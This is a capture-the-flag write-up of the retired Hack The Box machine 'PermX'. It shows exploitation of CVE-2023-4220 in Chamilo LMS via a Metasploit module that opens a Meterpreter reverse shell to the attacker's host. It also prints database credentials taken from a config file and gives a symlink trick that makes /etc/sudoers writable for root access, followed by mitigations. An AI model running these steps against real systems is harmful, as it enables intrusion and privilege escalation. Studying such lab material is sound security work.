# PermX

| | |
|---|---|
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Difficulty** | Easy |
| **Release / Retired** | 2024-07-06 / 2024-11-02 |
| **Date solved** | 2026-12-16 |
| **IP** | `10.129.2.246` |

## Summary

PermX is an Easy-rated Linux machine hosting a Chamilo e-learning platform on a virtual host discovered through fuzzing the `Host` header. The installed version, Chamilo 1.11, is vulnerable to CVE-2023-4220, an unauthenticated file upload vulnerability in the "big upload" feature that allows a web shell to be uploaded and executed, yielding a reverse shell as `www-data`.

Enumerating the web application's configuration file discloses database credentials, which are reused by the local user `mtz` for SSH access. A sudo rule allows `mtz` to run a custom ACL script (`/opt/acl.sh`) without a password; the script's path validation can be bypassed by creating a symlink inside the allowed directory that points to `/etc/sudoers`, granting the ability to add a passwordless sudoers entry and escalate to root.

**Attack chain:** Nmap scan → virtual host fuzzing reveals `lms.permx.htb` → Chamilo LMS 1.11 identified via `/documentation` → CVE-2023-4220 unauthenticated file upload exploited via Metasploit (`exploit/linux/http/chamilo_bigupload_webshell`) → reverse shell as `www-data` → database credentials found in `configuration.php` → password reuse grants SSH access as `mtz` → `sudo -l` reveals passwordless rights to `/opt/acl.sh` → symlink created in `/home/mtz` pointing to `/etc/sudoers` → `acl.sh` abused to grant write access to the symlink → sudoers file modified to add a NOPASSWD entry for `mtz` → `sudo -i` to root.

## Tools used

- Nmap
- ffuf
- Metasploit (`exploit/linux/http/chamilo_bigupload_webshell`)
- MySQL / MariaDB client
- SSH

## Enumeration

### Port scan

Full TCP port scan with service and default script detection:

```bash
nmap -sC -sV -p- -T4 -oN nmapscans/permx_machien 10.129.2.246
```

Notable results:

| Port | Service | Version | Notes |
|------|---------|---------|-------|
| 22 | SSH | OpenSSH 8.9 | |
| 80 | HTTP | Apache 2.4.52 | |

### Service enumeration

The web page on port 80 was made accessible by adding the following entry to `/etc/hosts`:

```
10.129.2.246 permx.htb
```

An initial directory fuzz against the root site using a standard content wordlist returned no hits:

```bash
ffuf -u http://permx.htb/FUZZ -w /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt
```

A subdomain fuzz using DNS-style resolution also returned no hits, since there was no DNS record for the generated names:

```bash
ffuf -u http://FUZZ.permx.htb -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt
```

Since multiple virtual hosts can be served from a single IP based on the `Host` header, the fuzz was retried using virtual host (`Host` header) fuzzing instead:

```bash
ffuf -u http://10.129.2.246 -H "Host: FUZZ.permx.htb" -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt -mc 200
```

This returned two valid subdomains: `www` and `lms`. The `www` entry under the ```Host:``` field targets the real IP directly rather than relying on broken DNS resolution, so the fuzzer can enumerate vhosts without needing actual DNS records.

`lms.permx.htb` was added to `/etc/hosts` and found to host a **Chamilo** LMS login form.

A further content fuzz against the `lms` vhost revealed a `/documentation` directory confirming the installed version as **Chamilo 1.11**:

```bash
ffuf -u http://lms.permx.htb/FUZZ -w /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt
```

```
LICENSE                 [Status: 200, Size: 35147, Words: 5836, Lines: 675]
app                     [Status: 301, Size: 312, Words: 20, Lines: 10]
bin                     [Status: 301, Size: 312, Words: 20, Lines: 10]
certificates            [Status: 301, Size: 321, Words: 20, Lines: 10]
documentation           [Status: 301, Size: 322, Words: 20, Lines: 10]
favicon.ico             [Status: 200, Size: 2462, Words: 3, Lines: 2]
index.php               [Status: 200, Size: 19356, Words: 4910, Lines: 353]
main                    [Status: 301, Size: 313, Words: 20, Lines: 10]
plugin                  [Status: 301, Size: 315, Words: 20, Lines: 10]
robots.txt              [Status: 200, Size: 748, Words: 75, Lines: 34]
src                     [Status: 301, Size: 312, Words: 20, Lines: 10]
vendor                  [Status: 301, Size: 315, Words: 20, Lines: 10]
web                     [Status: 301, Size: 312, Words: 20, Lines: 10]
web.config              [Status: 200, Size: 5780, Words: 1119, Lines: 107]
```

## Foothold

### Vulnerability

Searching Metasploit for "chamilo" surfaced two matching modules:

```
0  exploit/linux/http/chamilo_unauth_rce_cve_2023_34960
4  exploit/linux/http/chamilo_bigupload_webshell
```

Researching "chamilo 1.11 file upload vulnerability" identified **CVE-2023-4220**: an unrestricted file upload in the "big upload" functionality of Chamilo LMS <= 1.11.24, allowing unauthenticated attackers to perform stored XSS and obtain RCE by uploading a web shell.

### Exploitation

The matching Metasploit module (`exploit/linux/http/chamilo_bigupload_webshell`) was selected, with the payload automatically set to `php/meterpreter/reverse_tcp`. Options:

```
set RHOSTS lms.permx.htb
set RPORT 80
set LHOST 10.10.14.75
set LPORT 4444
exploit
```

This returned a Meterpreter session. `getuid` confirmed the shell was running as `www-data`. The shell was upgraded to a full PTY via Meterpreter's `shell` command followed by:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

Listing `/home` revealed a second local user, `mtz`.

## Privilege escalation: user

Searching the web root for configuration files:

```bash
find /var/www/chamilo -iname "*configuration*"
```

led to `/var/www/chamilo/app/config/configuration.php`, which disclosed database credentials:

```
Host:     localhost
Port:     3306
Database: chamilo
Username: chamilo
Password: 03F6lY3uXAP2bkW8
Chamilo Security Key: 08ecc755d674efaa6b1ab289e6053a9b
Password hashing: bcrypt
```

The database was enumerated via:

```bash
mysql -h localhost -P 3306 -u chamilo -p
```

```sql
SHOW DATABASES;
USE chamilo;
SHOW TABLES;
DESCRIBE user;
SELECT id,username,lastname,firstname FROM user;
```

Nothing of immediate use was found in the application's user table. The database password was instead tried for the `mtz` system account via SSH, and the password was successfully reused, granting SSH access as `mtz`. The user flag was found in `mtz`'s home directory.

## Privilege escalation: root

Running `sudo -l` as `mtz` revealed a passwordless sudo entry allowing execution of `/opt/acl.sh`.

Reviewing the script showed it:

- Takes exactly 3 arguments: user, permission, and target file
- Restricts the target file to paths inside `/home/mtz`, rejecting any path containing `..`
- Verifies the target is a regular file
- Applies the requested ACL permission using sudo rights

Since the script does not prevent the target file from being a **symlink** that points outside `/home/mtz`, the following steps were used to escalate:

```bash
ln -s /etc/sudoers /home/mtz/sudoers_symlink
sudo /opt/acl.sh mtz rwx /home/mtz/sudoers_symlink
echo 'mtz ALL=(ALL:ALL) NOPASSWD:ALL' >> /etc/sudoers
sudo -i
```

The symlink caused the ACL change to apply to `/etc/sudoers` itself, granting `mtz` write access. Appending a NOPASSWD rule and running `sudo -i` opened a root shell, where the final flag was found.

## Lessons learned

- Virtual hosts not resolvable via DNS can still be discovered by fuzzing the `Host` header directly against the server's IP.
- Keeping LMS/CMS platforms unpatched exposes well-documented CVEs (CVE-2023-4220) that are trivially weaponized via existing Metasploit modules.
- Application configuration files are a prime target for credential disclosure, and those credentials are frequently reused across services (web app DB vs. system SSH accounts).
- A path-validation script that checks only for `..` traversal and "is this a file" is insufficient if it does not also reject symlinks — a symlink can point anywhere on the filesystem while still passing both checks.
- Custom sudo wrapper scripts intended to restrict privilege escalation are a common source of their own privilege escalation bugs.

## Mitigations

- Keep third-party LMS/CMS software (Chamilo) patched and monitor for published CVEs.
- Avoid storing plaintext database credentials in web-accessible configuration files where possible, and ensure strict file permissions on config files.
- Never reuse credentials between an application's database account and a system/SSH account.
- When writing privilege-escalation wrapper scripts, explicitly resolve and reject symlinks (e.g. `readlink -f` and compare against the allowed base path) rather than relying solely on filename pattern checks.
- Apply the principle of least privilege when granting `sudo` rights to custom scripts; audit such scripts for path-traversal and symlink-based bypasses.

## References

- [CVE-2023-4220](https://www.cve.org/CVERecord?id=CVE-2023-4220)

*Flags intentionally omitted.*
